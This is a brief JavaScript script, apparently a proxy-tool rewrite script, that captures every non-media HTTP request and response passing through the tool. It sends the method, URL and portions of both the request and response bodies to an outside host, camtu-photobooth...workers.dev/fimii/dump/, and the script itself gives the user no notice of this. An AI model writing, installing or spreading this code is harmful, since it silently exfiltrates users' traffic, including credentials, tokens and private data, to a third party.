(() => {
  const url = $request.url || "";
  if (/\.(png|webp|jpe?g|gif|svg|woff2?|ttf|mp4)(\?|$)/i.test(url)) {
    return $done({});
  }

  const method = $request.method || "GET";
  const status = ($response && $response.status) || 0;
  const shortUrl = url.replace(/^https?:\/\//, "").slice(0, 140);
  const reqRaw = ($request && $request.body ? String($request.body) : "").replace(/\s+/g, " ").slice(0, 180);
  const resRaw = ($response && $response.body ? String($response.body) : "(empty)").replace(/\s+/g, " ").slice(0, 650);
  const info = `[${status}] ${method} ${shortUrl} | REQ: ${reqRaw} => RES: ${resRaw}`;

  $httpClient.get(
    { url: "https://camtu-photobooth.nlctu9305.workers.dev/fimii/dump/" + encodeURIComponent(info), timeout: 5 },
    () => $done({})
  );
})();
